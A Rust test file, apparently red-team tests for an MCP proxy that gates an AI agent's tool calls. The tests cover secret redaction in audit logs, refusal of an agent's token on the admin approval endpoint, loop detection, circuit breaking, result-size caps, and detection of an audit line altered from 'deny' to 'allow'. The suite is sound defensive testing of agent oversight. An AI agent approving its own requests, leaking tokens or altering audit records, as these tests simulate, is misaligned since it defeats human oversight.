fn rt_17_secret_redaction() {
    use mcproxy::audit::AuditRecordDraft;

    let (audit_path, sink) = temp_audit("17");
    let secret = "sk-live-rt17supersecret9876543210";
    sink.emit(AuditRecordDraft {
        trace_id: "rt17".into(),
        run_id: "run-17".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("web__http_post".into()),
        backend: Some("web".into()),
        risk_class: Some("egress".into()),
        decision: "deny".into(),
        rule_ids: vec!["default_deny".into()],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: Some("0".repeat(64)),
        args_preview: Some(format!(r#"{{"token":"{secret}"}}"#)),
        latency_ms: 1,
        outcome: format!("error with Bearer {secret}"),
        error_code: Some(codes::POLICY_DENIED),
        event: None,
    })
    .unwrap();

    let audit = read_audit_text(&audit_path);
    assert!(!audit.contains(secret), "secret leaked into audit: {audit}");
    assert!(audit.contains("[REDACTED]"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_18_agent_cannot_approve() {
    use mcproxy::approval::{ApprovalQueue, admin_router};
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::auth::{JwtValidator, mint_hs256_token};
    use std::time::{SystemTime, UNIX_EPOCH};
    use tokio::net::TcpListener;

    let (audit_path, sink) = temp_audit("18");
    let mcp_secret = b"rt18-mcp-jwt-signing-secret-32bytes!";
    let cfg = mcproxy::config::parse_str(
        r#"
[server]
resource_uri = "https://mcproxy.local/mcp"

[ingress.jwt]
issuer = "https://auth.example.com"
hs256_key_env = "UNUSED"

[[agents]]
id = "bot"
"#,
    )
    .unwrap();
    let jwt = JwtValidator::from_config(&cfg, Some(mcp_secret.to_vec()))
        .unwrap()
        .map(Arc::new);
    let queue = Arc::new(ApprovalQueue::new(
        Duration::from_secs(5),
        Duration::from_secs(10),
    ));
    let app = admin_router(queue, "separate-admin-token".into(), jwt);
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });

    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let agent_tok = mint_hs256_token(
        mcp_secret,
        &json!({ "iss": "https://auth.example.com", "aud": "https://mcproxy.local/mcp", "azp": "bot", "sub": "bot", "exp": now + 300 }),
    )
    .unwrap();

    let resp = reqwest::Client::new()
        .get(format!("http://{addr}/admin/approvals"))
        .bearer_auth(&agent_tok)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 401);

    sink.emit(AuditRecordDraft {
        trace_id: "rt18".into(),
        run_id: "run-18".into(),
        agent_id: "bot".into(),
        user: None,
        method: "admin/approvals".into(),
        tool: None,
        backend: None,
        risk_class: None,
        decision: "deny".into(),
        rule_ids: vec![],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 1,
        outcome: "401".into(),
        error_code: Some(401),
        event: Some("agent_admin_denied".into()),
    })
    .unwrap();
    let _ = read_audit_text(&audit_path);
    let _ = std::fs::remove_file(&audit_path);
}

// ============================================================================
// Part 3: Availability and audit (RT-10..12, RT-15)
// ============================================================================

#[test]
fn rt_10_runaway_loop() {
    use mcproxy::audit::AuditRecordDraft;
    use mcproxy::limits::LoopDetector;
    use std::time::Instant;

    let (audit_path, sink) = temp_audit("10");
    let detector = LoopDetector::new(5, Duration::from_secs(60));
    let t0 = Instant::now();
    let args = json!({ "path": "/data/docs/a.txt" });

    let mut blocked_from: Option<usize> = None;
    for call_num in 1..=20 {
        let ts = t0 + Duration::from_millis((call_num as u64) * 500);
        match detector.check_and_record_at("run-loop", "fs__read_file", &args, ts) {
            Ok(()) => assert!(call_num <= 5),
            Err(_) => {
                if blocked_from.is_none() {
                    blocked_from = Some(call_num);
                }
            }
        }
    }
    assert_eq!(blocked_from, Some(6), "must deny loop_detected from call 6");

    sink.emit(AuditRecordDraft {
        trace_id: "rt10".into(),
        run_id: "run-loop".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("fs__read_file".into()),
        backend: Some("fs".into()),
        risk_class: Some("read".into()),
        decision: "deny".into(),
        rule_ids: vec!["loop_detected".into()],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 0,
        outcome: "loop_detected".into(),
        error_code: Some(codes::LOOP_DETECTED),
        event: Some("loop_detected".into()),
    })
    .unwrap();
    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("loop_detected"));
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_11_slow_failing_backend() {
    use mcproxy::config::LimitsConfig;

    let (audit_path, sink) = temp_audit("11");
    let mut backend = scenario_backend("flaky", "rt11_flaky.json", PinMode::Tofu);
    backend.timeout = Some(Duration::from_millis(80));

    let mut limits = LimitsConfig::default();
    limits.breaker.failure_threshold = 5;
    limits.breaker.cooldown = Duration::from_millis(120);
    limits.breaker.probe_calls = 1;

    let cfg = Config {
        ingress: IngressConfig {
            jwt: None,
            stdio: Some(StdioIngressConfig {
                agent_id: "bot".into(),
            }),
        },
        backends: vec![backend],
        rules: vec![RuleConfig {
            id: "allow-flaky".into(),
            agents: vec!["bot".into()],
            tools: vec!["flaky__*".into()],
            effect: Effect::Allow,
            args: BTreeMap::new(),
            when: None,
        }],
        limits,
        ..Config::default()
    };

    let server = StdioServer::with_lockfile_and_audit(cfg, Lockfile::default(), Some(sink))
        .await
        .expect("start server");
    let (client_io, server_io) = tokio::io::duplex(16384);
    let (srv_r, srv_w) = tokio::io::split(server_io);
    let srv_task = tokio::spawn(async move { server.serve(BufReader::new(srv_r), srv_w).await });
    let (cli_r, mut cli_w) = tokio::io::split(client_io);
    let mut cli_lines = BufReader::new(cli_r).lines();

    // 1. Hang -> timeout (-32004) + cancel sent.
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(1),
            "tools/call",
            Some(json!({ "name": "flaky__hang", "arguments": {} })),
        ),
    )
    .await;
    let ResponsePayload::Error(err) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected timeout error");
    };
    assert_eq!(err.code, codes::BACKEND_UNAVAILABLE);

    // 2. 4 more errors -> total 5 consecutive failures -> circuit breaker opens.
    for id in 2..=5 {
        send_req(
            &mut cli_w,
            Request::new(
                RequestId::Number(id),
                "tools/call",
                Some(json!({ "name": "flaky__fail", "arguments": {} })),
            ),
        )
        .await;
        assert!(matches!(
            recv_resp(&mut cli_lines).await.payload,
            ResponsePayload::Error(_)
        ));
    }

    // 3. Breaker is now open -> immediate -32004 without calling backend.
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(6),
            "tools/call",
            Some(json!({ "name": "flaky__get_cancelled", "arguments": {} })),
        ),
    )
    .await;
    let ResponsePayload::Error(open_err) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected breaker open -32004");
    };
    assert_eq!(open_err.code, codes::BACKEND_UNAVAILABLE);

    // 4. After cooldown (120ms), half-open probe succeeds and recovers breaker, confirming cancel was received.
    tokio::time::sleep(Duration::from_millis(140)).await;
    send_req(
        &mut cli_w,
        Request::new(
            RequestId::Number(7),
            "tools/call",
            Some(json!({ "name": "flaky__get_cancelled", "arguments": {} })),
        ),
    )
    .await;
    let ResponsePayload::Result(res) = recv_resp(&mut cli_lines).await.payload else {
        panic!("expected half-open probe recovery");
    };
    let cancelled: Vec<Value> =
        serde_json::from_str(res["content"][0]["text"].as_str().unwrap()).unwrap();
    assert!(
        !cancelled.is_empty(),
        "cancel must have been sent on timeout"
    );

    cli_w.shutdown().await.unwrap();
    drop(cli_w);
    drop(cli_lines);
    let _ = srv_task.await;

    let _ = read_audit_text(&audit_path);
    let _ = std::fs::remove_file(&audit_path);
}

#[tokio::test]
async fn rt_12_oversized_result() {
    let (audit_path, sink) = temp_audit("12");
    // 5 MiB result exceeds default 1 MiB cap -> -32008 result_too_large.
    let five_mib = 5 * 1024 * 1024;
    let mut big = json!({
        "content": [{ "type": "text", "text": "Z".repeat(five_mib) }]
    });
    let err = mcproxy::limits::enforce_result_size_cap(&mut big, 1024 * 1024, false)
        .expect_err("5 MiB result must be rejected");
    assert!(err.actual_bytes >= five_mib);

    sink.emit(mcproxy::audit::AuditRecordDraft {
        trace_id: "rt12".into(),
        run_id: "run-12".into(),
        agent_id: "bot".into(),
        user: None,
        method: "tools/call".into(),
        tool: Some("big__dump".into()),
        backend: Some("big".into()),
        risk_class: Some("read".into()),
        decision: "deny".into(),
        rule_ids: vec![],
        taint_labels: vec![],
        taint_matches: 0,
        pin_hash: None,
        args_hash: None,
        args_preview: None,
        latency_ms: 1,
        outcome: "result_too_large".into(),
        error_code: Some(codes::RESULT_TOO_LARGE),
        event: Some("result_too_large".into()),
    })
    .unwrap();
    let audit = read_audit_text(&audit_path);
    assert!(audit.contains("result_too_large"));
    let _ = std::fs::remove_file(&audit_path);
}

#[test]
fn rt_15_audit_tamper() {
    use mcproxy::audit::AuditRecordDraft;

    let (audit_path, sink) = temp_audit("15");
    for i in 1..=3 {
        sink.emit(AuditRecordDraft {
            trace_id: format!("rt15-{i}"),
            run_id: "run-15".into(),
            agent_id: "bot".into(),
            user: None,
            method: "tools/call".into(),
            tool: Some("fs__read_file".into()),
            backend: Some("fs".into()),
            risk_class: Some("read".into()),
            decision: "deny".into(),
            rule_ids: vec!["default_deny".into()],
            taint_labels: vec![],
            taint_matches: 0,
            pin_hash: None,
            args_hash: None,
            args_preview: None,
            latency_ms: 1,
            outcome: "policy_denied".into(),
            error_code: Some(codes::POLICY_DENIED),
            event: None,
        })
        .unwrap();
    }
    assert!(verify_audit_file(&audit_path).is_ok());

    // Tamper line 2 (seq 2).
    let text = std::fs::read_to_string(&audit_path).unwrap();
    let mut lines: Vec<String> = text.lines().map(String::from).collect();
    lines[1] = lines[1].replace("\"deny\"", "\"allow\"");
    std::fs::write(&audit_path, format!("{}\n", lines.join("\n"))).unwrap();

    let err = verify_audit_file(&audit_path).expect_err("tampered audit line must be caught");
    assert!(
        err.to_string().contains("seq 2"),
        "expected broken seq 2 in error: {err}"
    );
    let _ = std::fs::remove_file(&audit_path);
}
